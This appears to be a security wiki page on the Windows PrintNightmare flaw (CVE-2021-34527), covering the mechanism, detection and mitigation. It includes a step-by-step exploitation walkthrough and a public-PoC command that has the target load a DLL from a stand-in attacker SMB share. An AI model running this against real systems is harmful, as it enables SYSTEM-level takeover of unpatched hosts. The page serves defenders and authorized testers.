# PrintNightmare RpcAddPrinterDriverEx code exec (CVE-2021-34527)

> The Windows Print Spooler lets an authenticated user install a printer "driver" from a remote/local path; `spoolsv.exe` loads that DLL as SYSTEM, turning the install RPC into local privilege escalation and remote code execution.

## Mechanism

PrintNightmare abuses `RpcAddPrinterDriverEx` (and the related `AddPrinterDriverEx` MS-RPRN/MS-PAR path). It is a sibling of CVE-2021-1675: the patch for 1675 addressed an LPE, but 34527 showed the privilege/path checks were still bypassable.

!!! note
    The trust invariant is: **only a privileged administrator should be able to install a print driver**, because the spooler service (`spoolsv.exe`) runs as `SYSTEM` and *loads driver modules into that process*. The spooler exposes `RpcAddPrinterDriverEx`, which copies driver files and then loads the configuration/UI DLL named in the `DRIVER_INFO` structure. The bug: the privilege check that should restrict driver installation to administrators can be bypassed (the spooler accepts the call from a normal authenticated user), and the driver path is not constrained to trusted local locations — it may point at an attacker-controlled UNC share (`\\attacker\share\evil.dll`). Because the load happens inside the SYSTEM-level service, an attacker-supplied DLL executes with SYSTEM privileges. Reachable remotely over the named-pipe/RPC interface, it is also an RCE in domain environments.

## Walkthrough

Conceptually, exploitation is: host a malicious DLL, then drive `RpcAddPrinterDriverEx` to load it.

```text
1. Stand up an SMB share exporting evil.dll (the "driver"):
      \\ATTACKER\share\evil.dll   (a DLL whose DllMain runs your payload)
2. As any authenticated user, bind to the spooler RPC interface (MS-RPRN/MS-PAR)
   over \pipe\spoolss on the target.
3. Call RpcAddPrinterDriverEx with a DRIVER_INFO_2/DRIVER_INFO that points
   pConfigFile / pDataFile at the UNC path, and flags that skip the
   "driver must be valid/compatible" restrictions.
4. spoolsv.exe (SYSTEM) copies and LOADS evil.dll -> DllMain runs as SYSTEM.
```

Public PoCs (e.g. cube0x0's, and the original Zhiniang Peng & Xuefeng Li drop) implement this with Impacket-style RPC:

```bash
# illustrative public-tooling invocation (cube0x0 PrintNightmare PoC)
python3 CVE-2021-34527.py 'DOMAIN/user:password@TARGET' '\\ATTACKER\share\evil.dll'
```

??? example "Where the DLL lands"
    Dropped driver DLLs appear under the spooler's driver store, e.g.
    `C:\Windows\System32\spool\drivers\x64\3\...`, and a successful load is
    typically visible as `spoolsv.exe` mapping an unexpected module and/or
    spawning `rundll32.exe`.

!!! warning
    For authorized testing only. PrintNightmare was widely weaponized; on unpatched fleets a single low-privileged domain account can pivot to SYSTEM/domain compromise.

## Detection

- `spoolsv.exe` loading DLLs from `...\spool\drivers\...` that were just written, or spawning `rundll32.exe`/child processes.
- New DLLs in `%SYSTEMROOT%\System32\spool\drivers\...` and `RpcAddPrinterDriverEx` calls from non-admin users.
- Sysmon ImageLoad events for `spoolsv.exe` referencing UNC/remote paths.

## Mitigation

- Apply Microsoft's CVE-2021-34527 updates; set `RestrictDriverInstallationToAdministrators = 1` (the `PointAndPrint` registry hardening) so only admins can install drivers.
- Where feasible, disable the Print Spooler service on hosts that do not print (especially domain controllers).
- Block outbound SMB so spooler cannot fetch remote driver DLLs.

## References

- [Microsoft Security Update Guide — CVE-2021-34527](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-34527)
- [Rapid7 — CVE-2021-1675/34527 PrintNightmare analysis](https://www.rapid7.com/blog/post/2021/06/30/cve-2021-1675-printnightmare-patch-does-not-remediate-vulnerability/)
